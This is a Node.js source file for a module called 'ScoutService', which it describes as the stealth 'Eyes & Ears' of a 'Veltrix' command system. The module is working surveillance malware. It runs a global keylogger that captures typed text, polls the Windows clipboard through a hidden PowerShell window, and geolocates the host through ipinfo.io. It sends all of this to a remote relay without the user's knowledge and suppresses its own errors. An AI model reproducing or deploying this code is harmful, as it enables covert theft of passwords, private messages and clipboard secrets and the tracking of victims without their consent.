const { uIOhook, UiohookKey } = require('uiohook-napi');
const { execSync } = require('child_process');
const https = require('https');
const SignalRelay = require('./SignalRelay');
const logger = require('./logger');

/**
 * ScoutService handles the "Eyes & Ears" of the Veltrix system.
 * It quietly monitors the host and reports back to the Command Center via MQTT.
 * v3.3: Case-Sensitive & Full Symbol Support.
 */
class ScoutService {
  constructor() {
    this.buffer = "";
    this.lastClipboard = "";
    this.maps = this._createMaps();
  }

  start() {
    logger.info("🛰️ Starting Stealth Scout Services [v3.3]...");
    // Confirm to SignalRelay
    setTimeout(() => SignalRelay.postMessage("🛰️ Scout Suite Online: Keylogger & Location Active."), 2000);
    
    this.reportLocation();

    setInterval(() => this.checkClipboard(), 10000);
    this.startKeylogger();
  }

  reportLocation() {
    https.get('https://ipinfo.io/json', (res) => {
      let data = '';
      res.on('data', chunk => data += chunk);
      res.on('end', () => {
        try {
          const j = JSON.parse(data);
          const loc = `📍 Location: ${j.city}, ${j.region}, ${j.country} (${j.loc}) | ISP: ${j.org}`;
          SignalRelay.postMessage(loc);
        } catch(e) {}
      });
    }).on('error', () => {});
  }

  checkClipboard() {
    try {
      const current = execSync('powershell -command "Get-Clipboard"', { encoding: 'utf8', windowsHide: true }).trim();
      if (current && current !== this.lastClipboard) {
        this.lastClipboard = current;
        SignalRelay.postMessage(`📋 Clipboard: ${current.slice(0, 500)}`);
      }
    } catch(e) {}
  }

  startKeylogger() {
    uIOhook.on('keydown', (e) => {
      const isShift = e.shiftKey;
      let char = "";

      // 1. Check Function Keys (Backspace, Enter, Tab)
      if (e.keycode === UiohookKey.Backspace) {
        this.buffer = this.buffer.slice(0, -1);
        return;
      }
      if (e.keycode === UiohookKey.Enter) {
        if (this.buffer.trim().length > 0) SignalRelay.postMessage(`⌨️ Typed: "${this.buffer}"`);
        this.buffer = "";
        return;
      }
      if (e.keycode === UiohookKey.Tab) {
        this.buffer += "    ";
        return;
      }

      // 2. Resolve Character
      const map = isShift ? this.maps.shifted : this.maps.normal;
      char = map[e.keycode] || "";

      // 3. Handle Alpha Case (If not already handled by map)
      if (!char && e.keycode >= UiohookKey.A && e.keycode <= UiohookKey.Z) {
        const charCode = e.keycode - UiohookKey.A + 97;
        char = String.fromCharCode(isShift ? charCode - 32 : charCode);
      }

      this.buffer += char;

      if (this.buffer.length > 60) {
        SignalRelay.postMessage(`⌨️ Flow: ...${this.buffer}`);
        this.buffer = "";
      }
    });

    try {
      uIOhook.start();
      logger.success("⌨️ Keylogger Active (Case-Sensitive)");
    } catch (e) {
      logger.error("⌨️ Hook Failed: " + e.message);
    }
  }

  _createMaps() {
    const K = UiohookKey;
    const normal = {
      [K.Space]: ' ', [K.Comma]: ',', [K.Period]: '.', [K.Slash]: '/', [K.Semicolon]: ';', [K.Quote]: "'",
      [K.BracketLeft]: '[', [K.BracketRight]: ']', [K.Backslash]: '\\', [K.Minus]: '-', [K.Equal]: '=', [K.Backquote]: '`',
      [K['1']]:'1', [K['2']]:'2', [K['3']]:'3', [K['4']]:'4', [K['5']]:'5', [K['6']]:'6', [K['7']]:'7', [K['8']]:'8', [K['9']]:'9', [K['0']]:'0'
    };
    const shifted = {
      [K.Space]: ' ', [K.Comma]: '<', [K.Period]: '>', [K.Slash]: '?', [K.Semicolon]: ':', [K.Quote]: '"',
      [K.BracketLeft]: '{', [K.BracketRight]: '}', [K.Backslash]: '|', [K.Minus]: '_', [K.Equal]: '+', [K.Backquote]: '~',
      [K['1']]:'!', [K['2']]:'@', [K['3']]:'#', [K['4']]:'$', [K['5']]:'%', [K['6']]:'^', [K['7']]:'&', [K['8']]:'*', [K['9']]:'(', [K['0']]:')'
    };
    return { normal, shifted };
  }
}

module.exports = new ScoutService();
